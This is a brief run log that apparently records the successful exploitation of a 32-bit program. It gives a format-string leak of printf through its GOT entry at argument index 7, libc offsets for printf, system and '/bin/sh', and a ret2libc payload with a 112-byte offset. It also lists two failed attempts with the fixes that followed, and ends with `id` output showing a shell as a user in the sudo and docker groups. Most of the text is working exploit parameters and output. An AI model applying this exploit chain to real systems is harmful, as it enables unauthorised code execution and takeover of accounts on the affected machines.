# Run Log

started_at: 1796177031.350361539

shell_at: 1796177135.175812250

## Failed attempts before success

- Failure 1: exploit script waited for a second `Leak> ` prompt that never comes (EOF).
  Numeric value changed afterwards: number of prompt reads `2` → `1`.
- Failure 2: leak was parsed from the first 4 output bytes, which were the literal
  `p32(printf@got)` prefix (`0x804c004`) rather than the dereferenced pointer, so the
  payload used a bogus libc base and segfaulted.
  Numeric value changed afterwards: leak read size `4` → `8` (discard first `4` bytes).

Total failed exploit attempts: 2

## Successful exploit values

- Format-string argument index of buffer: 7
- Leaked: printf@libc via `%7$s` on `printf@got` (0x804c004)
- libc: /lib32/libc.so.6 (glibc 2.43)
- Offset to return address: 112
- libc offsets: printf 0x5c440, system 0x53d20, "/bin/sh" 0x1cb167
- Payload: `A`*112 + p32(system) + p32(ret) + p32("/bin/sh")

## Final `id` output

```
uid=1000(r1muru) gid=1000(r1muru) groups=1000(r1muru),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),106(docker)
```
